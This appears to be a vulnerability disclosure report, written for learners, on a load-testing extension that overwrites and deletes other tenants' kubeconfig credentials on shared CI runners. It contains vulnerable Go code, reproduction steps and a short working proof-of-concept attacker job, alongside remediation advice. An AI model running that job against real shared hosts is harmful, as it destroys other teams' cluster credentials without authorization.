# Unauthorized Kubeconfig Mutation on a Shared Execution Host

| Field | Details |
|---|---|
| **Report ID** | RPT-SRC-019 |
| **Category** | Source Code Review |
| **Severity** | Medium |
| **CVSS v3.1** | 6.8 (`CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:L`) |
| **CWE** | CWE-732: Incorrect Permission Assignment for Critical Resource; CWE-425: Direct Request ("Forced Browsing"); related CWE-274 |
| **OWASP** | Not applicable. |
| **Affected Component** | A test-environment extension for a command-line load-testing runtime, and its kubeconfig context helper |
| **Status** | Reported |

---

## 1. Executive Summary

A test-environment extension for a load-testing runtime names a virtual cluster after a caller-supplied string and writes that name into the shared `~/.kube/config` of the host. If the name matches another tenant's existing context, the extension overwrites that tenant's cluster and user credential records and, on teardown, deletes the context. One tenant's ordinary test run can therefore permanently destroy another tenant's saved credentials on a shared runner.

## 2. Vulnerability Description

The extension creates a throwaway virtual cluster whose name is chosen by the job. The name is used verbatim as the virtual-cluster name and as the kubeconfig context, cluster, and user name. Two operations are dangerous:

- On creation, the virtual-cluster CLI writes entries under that name and, if entries with the same name already exist, overwrites them in place.
- On deletion, the extension deletes the kubeconfig context by that name without verifying that the context was created by this run.

The context-deletion helper removes only the context entry, leaving the matching cluster and user entries — now holding the throwaway cluster's credentials — behind as orphans. Because the name is not secret and is easily guessed, a different tenant that shares the same operating-system user and the same kubeconfig can be affected without any action on their part.

## 3. Affected Component

- Application / module: test-environment extension; environment lifecycle and kubeconfig context helper
- Endpoint or file: `/app/environment.<ext>` (`Create`, `Delete`), `/app/context.<ext>` (`SetContext`, `DeleteContext`)
- Version: `Not disclosed`

## 4. Root Cause Analysis

Deletion removes the context purely by name, with no ownership check:

```go
func (e *Environment) Delete(ctx context.Context) error {
    if err := virtualcluster.Delete(ctx, e.Name); err != nil {
        return err
    }
    return kubeconfig.DeleteContext(e.opts.ConfigPath, e.Name)
}
```

Creation passes the same caller-controlled name straight through:

```go
func (e *Environment) Create(ctx context.Context) error {
    return virtualcluster.Create(ctx, e.Name)
}
```

The helper then deletes only the context entry from the shared file:

```go
func DeleteContext(configPath, name string) error {
    rawCfg, err := clientcmd.LoadFromFile(configPath)
    if err != nil {
        return err
    }
    if _, ok := rawCfg.Contexts[name]; !ok {
        return nil
    }
    delete(rawCfg.Contexts, name)
    return clientcmd.ModifyConfig(configPath, rawCfg, true)
}
```

The existence check at `DeleteContext`/`SetContext` confirms only whether an entry is present, not who created it. There is no owner tag, no recorded set of names created by this extension, and no file locking around the kubeconfig read-modify-write. Writes always target the default kubeconfig path, i.e. the shared credential file.

## 5. Prerequisites and Attack Scenario

- A shared execution host (CI/CD runner or test host) where multiple teams' jobs run under the same operating-system user and share one `~/.kube/config`.
- The attacker can run their own job on that host; the virtual-cluster CLI is installed (a normal prerequisite of the extension).
- The attacker knows or guesses one of the victim's context names. Common names (`default`, `prod`, `staging`, a generated cluster name) are easily guessed, and a context name is not a secret.
- The victim takes no action and need not even be active.

Attack narrative: the attacker's job instantiates the environment with the victim's context name. On initialization, the virtual-cluster CLI overwrites the victim's cluster and user records (server address, CA, client certificate, client key). On teardown, the extension deletes the victim's context entry, leaving the orphaned cluster/user entries. The victim's original private key is unrecoverable from the kubeconfig because no second copy exists there.

## 6. Steps to Reproduce

1. Prepare a machine that plays the shared runner with the cluster tooling installed, and build the runtime with the extension under test.
2. Create a local cluster and note its current context name.
3. Create a victim context with its own independent credentials (own CA, client certificate, client key) and add it to the shared `~/.kube/config`; record fingerprints of the server address, CA, certificate, and key before the test.
4. Write an attacker job whose only payload is the environment name set to the victim's context name, with setup calling `init()` and teardown calling `delete()`.
5. Run the job on the shared host and observe `init()` and `delete()` returning successfully.
6. List the contexts; the victim's context is gone.
7. Recompute the fingerprints for the victim's cluster and user entries; all three have changed, now reflecting the throwaway cluster's data.
8. Optionally, watch the current-context flip to the victim's name during the run and back afterwards.

## 7. Proof of Concept

Victim context before the attack (fingerprints abbreviated):

```text
context server : https://cluster.example.internal:<PORT>
cluster CA     : [REDACTED]
client cert    : [REDACTED]
client key     : [REDACTED]
```

Attacker job:

```js
import { Environment } from 'loadgen/x/environment';
export const options = { setupTimeout: '600s' };
const env = new Environment({ name: "victim-context", implementation: "virtualcluster" });
export function setup() { console.log("INIT=" + env.init()); }
export default function () {}
export function teardown() { console.log("DELETE=" + env.delete()); }
```

```text
$ ./loadgen run --vus 1 --iterations 1 team-a.js
level=info msg="INIT=null"
level=info msg="DELETE=null"
```

After `init()`, the victim's cluster/user records were overwritten:

```text
context server : https://127.0.0.1:<PORT>
cluster CA     : [REDACTED]
client cert    : [REDACTED]
client key     : [REDACTED]
```

After `delete()`:

```text
contexts : ['local-cluster']                 # victim context deleted
clusters : ['local-cluster', 'victim-context']   # orphan, now the throwaway data
users    : ['local-cluster', 'victim-context']
```

Fingerprint comparison:

```text
state           server                                   CA        cert      key
before          https://cluster.example.internal:<PORT>   [REDACTED] [REDACTED] [REDACTED]
after init()    https://127.0.0.1:<PORT>                 [REDACTED] [REDACTED] [REDACTED]
after delete()  https://127.0.0.1:<PORT>                 [REDACTED] [REDACTED] [REDACTED]
```

All three fingerprints change and the originals never reappear.

## 8. Evidence

| ID | What was done | What was observed |
|---|---|---|
| E-01 | Created a victim context with independent credentials and recorded fingerprints | Server, CA, certificate, and key recorded before the attack |
| E-02 | Ran the attacker job naming the environment after the victim's context | `init()` and `delete()` both reported success |
| E-03 | Listed contexts after the run | The victim's context was deleted |
| E-04 | Recomputed the victim's cluster/user fingerprints | All three changed to the throwaway cluster's values |
| E-05 | Listed clusters and users after deletion | Orphan cluster/user entries remained under the victim's name |
| E-06 | Observed the current-context during the run | It flipped to the victim's name and then back |
| E-07 | Attempted to use the victim's original key afterwards | The original credential material was no longer present |

## 9. Impact

- **Confidentiality:** None. The credentials are destroyed, not disclosed, by this finding.
- **Integrity:** High. Unique credential material — the client private key, client certificate, and CA under the victim's context name — is overwritten without authorization and is unrecoverable from the kubeconfig.
- **Availability:** Low. The victim loses access to the affected cluster until new credentials are issued; the cluster itself is untouched, so access can be restored out of band. If the victim has no alternate credential path, availability would be High.
- **Business impact:** A tenant loses access to its cluster through another tenant's routine test run on a shared runner, crossing a real tenant boundary.

## 10. Severity Justification

The vector `AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:L` scores 6.8 (Medium).

- **Attack Vector: Local** — exploitation is by running a job on the shared host that holds the victim's kubeconfig.
- **Attack Complexity: Low** — a two-line script with no race or special timing.
- **Privileges Required: None** — the job runs as the same unprivileged user that owns the shared kubeconfig.
- **User Interaction: None** — the victim does nothing.
- **Scope: Unchanged** — the vulnerable component and the affected resource are under the same OS-user authority.
- **Confidentiality: None** — credentials are destroyed, not disclosed.
- **Integrity: High** — the victim's unique credential material is overwritten and deleted.
- **Availability: Low** — access can be restored out of band, so the loss is partial and recoverable.

Delivering the malicious job over the network would raise the vector to network, and a host where the kubeconfig is the only credential store would raise availability to High.

## 11. Remediation

1. Track which kubeconfig contexts the extension created (for example a unique owner annotation written at creation) and refuse to delete any context that lacks that marker.
2. At creation, refuse to reuse or overwrite an existing context/cluster/user unless the user opts in, by comparing against a recorded "created by us" set.
3. When deleting, also remove the associated cluster and user entries, or leave the context in place, and make code and documentation agree.
4. Serialize kubeconfig access with a file lock to avoid read-modify-write races.

Illustrative example (not from the affected system):

```diff
- return kubeconfig.DeleteContext(e.opts.ConfigPath, e.Name)
+ if !e.ownsContext(e.Name) {
+     return fmt.Errorf("refusing to delete a context this run did not create")
+ }
+ return kubeconfig.DeleteContext(e.opts.ConfigPath, e.Name)
```

## 12. Key Takeaways for Learners

- Names in a shared resource namespace are not secrets; never use an attacker-chosen name as a deletion key without an ownership check.
- Overwrite-in-place semantics of third-party tooling can destroy data even when your own code only "creates" a resource.
- Demonstrate credential destruction with before/after fingerprints rather than asserting it.
- Partial deletion (context removed, cluster/user left) is worth reporting because it obscures the damage and leaves misleading artifacts.
- On shared runners, the OS-user boundary is often the only tenant boundary, so per-resource ownership checks matter.

## 13. Timeline

| Phase | When |
|---|---|
| Discovered | Day 0 |
| Reported | `Not provided in the original report.` |
| Fixed | `Not provided in the original report.` |

## 14. References

- CWE-732: Incorrect Permission Assignment for Critical Resource
- CWE-425: Direct Request ("Forced Browsing")
- CWE-274: Improper Handling of Insufficient Privileges
